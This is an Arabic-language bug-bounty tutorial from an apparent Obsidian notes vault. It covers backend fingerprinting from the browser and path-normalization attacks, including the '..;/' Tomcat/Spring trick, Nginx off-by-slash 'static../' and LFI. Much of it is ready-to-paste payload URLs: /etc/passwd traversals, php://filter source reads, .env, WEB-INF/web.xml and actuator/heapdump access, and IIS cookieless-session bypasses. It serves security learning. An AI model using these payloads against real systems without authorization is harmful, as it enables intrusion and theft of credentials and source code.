> 🧭 **Obsidian Navigation**: [[README|🏠 الرئيسية]] / [[01-reconnaissance/README|🔭 01. الاستطلاع والاستكشاف]] / [[01-reconnaissance/browser-engine-and-url-tricks|🦊 أسرار المتصفح وخدعة ..;/ وكشف المحرك]]

---

# 🦊 كورس الصيد السريع من المتصفح: كشف محرك الموقع، خدعة `..;/`، واكتشاف LFI بدون أدوات

> **المجال**: الاستطلاع اليدوي اللحظي من شريط عنوان المتصفح (Firefox Zero-Tool Recon & Parser Logic).  
> **الهدف**: فهم كيف يستطيع الصائد المحترف فتح موقع في Firefox، معرفة المحرك الخلفي (Engine) في ثوانٍ، وكتابة رموز خاصة في الرابط مثل `..;/` أو `static../` للوصول إلى **Local File Inclusion (LFI)** أو لوحات تحكم مخفية بدون تشغيل أي أداة فحص!

---

## 📌 1. اللغز الذي رأيته: كيف يكتشف الصائد ثغرة من شريط عنوان Firefox فقط؟

عندما تشاهد صائداً محترفاً يفتح موقعاً ويكتب في نهاية الرابط رموزاً مثل:
- `https://target.com/..;/`
- `https://target.com/app/..;/admin`
- `https://target.com/static../.env`
- `https://target.com/public/..;/..;/..;/etc/passwd`

هو لا يخمن عشوائياً! بل يطبق تقنية شهيرة جداً اكتشفها الباحث العالمي **Orange Tsai** تسمى:  
**"كسر منطق المحللات وتطبيع المسارات" (Breaking Parser Logic & Path Normalization)**.

تعتمد هذه الطريقة على **3 خطوات متتالية في المتصفح**:
1. **كشف المحرك المشغل للموقع (Fingerprinting the Engine)**.
2. **معرفة نقطة الضعف الخاصة بهذا المحرك مع البروكسي الأمامي**.
3. **حقن نمط التلاعب بالمسار (`..;/` أو غيره) للوصول لملفات السيرفر (LFI) أو تخطي الحماية**.

---

## 🔍 الخطوة 1: كيف تعرف المحرك المشغل للموقع (Engine) من Firefox فقط؟

حتى لو كان الموقع محمياً خلف Cloudflare أو Nginx، يمكنك معرفة المحرك الخلفي (Backend Engine) في أقل من دقيقة بهذه الطرق الأربع:

### أ) من اسم الكوكيز في المتصفح (`F12 -> Storage -> Cookies`)
أسماء الكوكيز تفضح لغة البرمجة والمحرك الخلفي فوراً:

| اسم الكوكي (Cookie Name) | المحرك ولغة البرمجة الخلفية | ماذا تجرب فوراً في الرابط؟ |
|---|---|---|
| `JSESSIONID` | **Java** (Apache Tomcat, Spring Boot, Jetty, WildFly, WebLogic) | جرب خدعة `..;/` و `;foo=bar/` ومسارات `/actuator/env` |
| `PHPSESSID` | **PHP** (Apache / Nginx + PHP-FPM) | جرب `index.php/..` وفلاتر `php://filter/` في معاملات الملفات |
| `ASP.NET_SessionId` أو `ASPSESSIONID` | **Microsoft IIS + ASP.NET** | جرب خدعة الجلسات `/(S(x))/` ورموز `~1` والتجاوز بالرموز `%2e%2e\` |
| `laravel_session` أو `XSRF-TOKEN` | **PHP Laravel** | ابحث عن `/.env` و `/_ignition/health-check` |
| `connect.sid` | **Node.js (Express)** | جرب Prototype Pollution وحقن مصفوفات في الرابط `?id[]=1` |
| `csrftoken` + `sessionid` | **Python (Django / Flask)** | جرب SSTI وإظهار صفحة خطأ Debug |

---

### ب) إجبار المحرك الخلفي على إظهار صفحة الخطأ الحقيقية (Error Page Forcing)
في الوضع الطبيعي، يظهر لك الموقع صفحة خطأ جميلة ومصممة (Custom 404 Page). لكن إذا أرسلت **رموزاً تكسر قواعد المسار**، يفشل القالب الجميل ويضطر المحرك الخلفي لإظهار صفحته الأصلية مع اسمه وإصداره!

جرب كتابة هذه الأنماط في نهاية رابط الموقع في Firefox:

1. **لفضح محرك Java Tomcat / Jetty / Spring Boot**:
   ```
   https://target.com/..;/
   https://target.com/;
   https://target.com/foo/..;/bar
   ```
   - إذا ظهرت صفحة زرقاء وبيضاء مكتوب فيها `HTTP Status 400 / 404 - Apache Tomcat` ➡️ **المحرك هو Tomcat!**
   - إذا ظهرت صفحة مكتوب فيها `Whitelabel Error Page` ➡️ **المحرك هو Java Spring Boot!**

2. **لفضح محرك الخادم عبر كسر ترميز الـ URL (Bad URL Encoding)**:
   ```
   https://target.com/%
   https://target.com/%00
   https://target.com/%2e%2e
   https://target.com/..%00/
   ```
   - إرسال علامة `%` غير مكتملة يجبر السيرفر الخلفي أو البروكسي (Apache / Nginx / IIS / Gunicorn) على الرد بصفحة `400 Bad Request` الافتراضية التي تحتوي في أسفلها على اسم السيرفر وإصداره!

3. **اختبار امتدادات الملفات الوهمية (Extension Probing)**:
   قارن شكل صفحة الخطأ بين هذه الروابط الثلاثة في Firefox:
   - `https://target.com/test1234.jsp`
   - `https://target.com/test1234.aspx`
   - `https://target.com/test1234.php`
   - إذا كانت `.php` و `.aspx` ترجعان صفحة خطأ Cloudflare أو Nginx العادية، بينما `.jsp` ترجع صفحة خطأ مختلفة في الشكل أو الحجم ➡️ فهذا يعني أن هناك سيرفر **Java** في الخلفية يستقبل كل ما ينتهي بـ `.jsp`!

---

## 💥 الخطوة 2: سر خدعة `..;/` وكيف تفتح ثغرات LFI ولوحات الإدارة!

بعد أن عرف الصائد أن الموقع يعمل بـ **Java (Tomcat / Spring / Jetty)** وخلف بروكسي مثل **Nginx** أو **Cloudflare** أو **Apache**، يبدأ فوراً باستغلال **اختلاف الفهم بين السيرفرين**.

### لماذا تنجح `..;/`؟ (الشرح الهندسي المبسط)

```mermaid
sequenceDiagram
    autonumber
    actor Hunter as متصفح Firefox
    participant Nginx as البروكسي الأمامي (Nginx / CDN)
    participant Tomcat as المحرك الخلفي (Java Tomcat / Spring)

    Hunter->>Nginx: GET /public/..;/admin
    Note over Nginx: يرى أن الرابط يبدأ بـ /public/<br/>ويعتبر "..;" اسم مجلد عادي!<br/>فيسمح بمرور الطلب ✅
    Nginx->>Tomcat: تمرير الطلب: /public/..;/admin
    Note over Tomcat: في لغة Java، الفاصلة المنقوطة ";"<br/>تعني بداية معامل وتُحذف عند المعالجة!<br/>فتتحول "/public/..;/admin" إلى "/public/../admin"<br/>أي: "/admin" 🔥
    Tomcat-->>Hunter: 200 OK (فتح لوحة الإدارة أو قراءة الملف!)
```

1. **البروكسي الأمامي (Nginx)**: مبرمج ليسمح للزوار بدخول مجلد `/public/` أو `/static/` فقط، ويمنع دخول `/admin` أو الخروج من المجلد عبر `../`. عندما تكتب `/public/..;/`، لا يفهم Nginx معنى الفاصلة المنقوطة `;`، فيظن أن `..;` هو اسم مجلد عادي داخل `/public/` ويسمح له بالمرور!
2. **المحرك الخلفي (Tomcat / Spring / Jetty)**: في مواصفات Java Servlet، الفاصلة المنقوطة `;` تُستخدم لتمرير معاملات الجلسة (مثل `;jsessionid=123`). لذلك يقوم Tomcat **بحذف الفاصلة المنقوطة** وما بعدها قبل قراءة المسار، فتتحول `..;/` عنده إلى `../` (أي ارجع خطوة للخلف في ملفات السيرفر)!

---

## 🧪 الخطوة 3: قاموس أنماط التلاعب بالروابط من المتصفح (URL Bar Arsenal)

عندما تفحص أي موقع في Firefox، جرب هذه الأنماط الذهبية مباشرة في شريط العنوان:

### 1. أنماط محركات Java (Tomcat / Spring Boot / Jetty)
```http
# 1. الرجوع خطوة للخلف لتجاوز حماية المسارات (403 Forbidden Bypass)
https://target.com/public/..;/admin
https://target.com/api/v1/public/..;/..;/internal/users

# 2. الوصول لبيئة ومفاتيح Spring Boot المخفية
https://target.com/..;/actuator/env
https://target.com/..;/actuator/health
https://target.com/..;/actuator/heapdump
https://target.com/api/..;/swagger-ui.html

# 3. الوصول للوحة تحكم Tomcat وملفات التهيئة (LFI)
https://target.com/..;/manager/html
https://target.com/static/..;/WEB-INF/web.xml
https://target.com/app/..;/..;/..;/..;/etc/passwd

# 4. حقن معامل فارغ بالفاصلة المنقوطة في نفس المسار
https://target.com/admin;
https://target.com/;param=1/admin
```

---

### 2. خدعة Nginx الشهيرة (Off-by-Slash Alias LFI): `static../`
إذا كان السيرفر يستخدم **Nginx**، كثيراً ما يخطئ المبرمجون في كتابة إعدادات مجلدات الصور والملفات الثابتة (`/static`، `/assets`، `/files`، `/images`، `/media`) وينسون وضع الشرطة المائلة `/` في نهاية كلمة `location /static`:

```nginx
# خطأ شائع جداً في إعدادات Nginx:
location /static {
    alias /var/www/app/static/;
}
```
بسبب غياب `/` بعد كلمة `/static`، إذا كتبت في متصفح Firefox:
```http
https://target.com/static../.env
https://target.com/static../config.php
https://target.com/static../settings.py
https://target.com/assets../etc/passwd
https://target.com/images../WEB-INF/web.xml
```
سيقوم Nginx بدمج النص ليصبح `/var/www/app/static/../.env` مما يخرجك من مجلد الصور ويجعلك تقرأ ملفات الكود المصدري وملفات السيرفر الحساسة فوراً (LFI)!

---

### 3. كيف يصطاد المحترفون ثغرة LFI مباشرة من المتصفح (بدون تخمين عشوائي)؟

عندما تفتح أي موقع، لا تبحث عن LFI في الصفحة الرئيسية الصماء، بل ابحث عن **الأماكن التي يقرأ فيها السيرفر ملفاً من القرص الصلب**:

#### أ) خدعة "فتح الصورة في تبويب جديد" (Open Image in New Tab)
1. انقر بالزر الأيمن على أي صورة أو شعار أو أيقونة داخل الموقع واختر **Open Image in New Tab**.
2. انظر جيداً إلى رابط الصورة في الأعلى:
   - إذا كان الرابط عادياً مثل: `https://target.com/images/logo.png` ⬅️ جرب خدعة Nginx: `https://target.com/images../.env` أو خدعة Java: `https://target.com/images/..;/WEB-INF/web.xml`.
   - أما إذا كان الرابط يجلب الصورة عبر **معامل (Parameter)** أو **مسار ديناميكي** مثل:
     ```
     https://target.com/loadImage?filename=logo.png
     https://target.com/api/v1/file/download?path=report.pdf
     https://target.com/avatar/view/user123.jpg
     ```
   - **فهنا منجم ذهب لثغرات LFI!** غير اسم الصورة في شريط العنوان فوراً إلى:
     ```
     https://target.com/loadImage?filename=../../../../etc/passwd
     https://target.com/loadImage?filename=....//....//....//etc/passwd
     https://target.com/loadImage?filename=/etc/passwd
     https://target.com/loadImage?filename=..%2f..%2f..%2f..%2fetc%2fpasswd
     https://target.com/loadImage?filename=..;/..;/..;/..;/etc/passwd
     ```

#### ب) فحص معاملات اللغة والقوالب في شريط العنوان
انظر هل يتغير الرابط عند تغيير لغة الموقع أو التنقل بين الصفحات؟
- `https://target.com/?lang=en` أو `https://target.com/?page=about` أو `https://target.com/?view=home`
- جرب فوراً:
  - `?lang=../../../../etc/passwd`
  - إذا كان الموقع يعمل بـ **PHP**، جرب قراءة كود السورس نفسه عبر فلتر Base64:
    ```
    https://target.com/?page=php://filter/convert.base64-encode/resource=index.php
    https://target.com/?page=php://filter/convert.base64-encode/resource=config
    ```

---

### 4. أنماط خاصة بسيرفرات Microsoft IIS / ASP.NET
إذا أظهر لك Wappalyzer أو الكوكيز أن الموقع يعمل على **IIS / ASP.NET**:
```http
# 1. تجاوز حماية المجلدات عبر Cookieless Session في الرابط
https://target.com/(S(x))/admin
https://target.com/(A(1)S(2))/admin/dashboard.aspx
https://target.com/api/(S(x))/internal/users

# 2. استخدام الشرطة العكسية الخاصة بويندوز (Backslash)
https://target.com/public\..\admin
https://target.com/download?file=..\..\..\..\windows\win.ini
```

---

## 🛠️ أهم 5 إضافات (Extensions) يجب تثبيتها في Firefox للصيد السريع

لكي تملك نفس بيئة الصائد الذي رأيته في الفيديو، ثبّت هذه الإضافات المجانية في Firefox:

1. **Wappalyzer**: تكشف لك بنقرة واحدة المحرك الخلفي، لغة البرمجة، البروكسي، وإصدار السيرفر بمجرد فتح الموقع.
2. **FoxyProxy Standard**: لتحويل حركة Firefox إلى Burp Suite بنقرة واحدة أو إيقافها.
3. **DotGit**: تفحص تلقائياً أثناء تصفحك لأي موقع ما إذا كان مجلد الكود المصدري `/.git/HEAD` أو `/.env` مفتوحاً للعامة وتنبهك بجرس!
4. **TruffeHog / Endpointer**: تستخرج مفاتيح الـ API والروابط المخفية من ملفات الجافاسكريبت مباشرة أثناء تصفحك.
5. **HackBar (أو PwnFox)**: شريط أدوات داخل Firefox يساعدك على عمل URL Encoding / Decoding و Base64 وتجربة حمولات LFI و SQLi و XSS مباشرة من المتصفح.

---

## 📋 ملخص الفحص السريع في 60 ثانية لأي موقع تفتحه في Firefox

```
1. افتح الموقع وانظر إلى Wappalyzer والكوكيز (هل هو Java أم PHP أم Nginx أم IIS؟).
2. جرب في نهاية الرابط: /..;/ و /% لترى صفحة الخطأ الحقيقية للمحرك الخلفي.
3. إذا كان Java/Tomcat/Spring: جرب /..;/admin و /..;/actuator/env و /..;/WEB-INF/web.xml.
4. إذا كان Nginx: خذ أي مجلد صور أو ملفات (/static أو /assets) وجرب /static../.env و /static../etc/passwd.
5. افتح أي صورة أو ملف PDF في تبويب جديد؛ إذا وجدت معاملاً مثل ?file= أو ?path=، جرب حمولات LFI فوراً!
```

---

## 🔗 روابط ذات صلة في مشروعك
- [[01-reconnaissance/00-hunting-compass-and-approaches|🧭 العودة إلى بوصلة الصائد ومدارس الصيد الأربع]]
- [[07-server-side-vulnerabilities/03-file-upload-and-traversal/path-traversal-and-lfi|📂 الدليل الكامل لثغرات LFI وتخطي المسارات وحمولاتها]]
- [[02-edge-and-infrastructure/01-reverse-proxy-hop-by-hop-headers|🌐 التلاعب بالبروكسي العكسي وترويسات الحماية]]

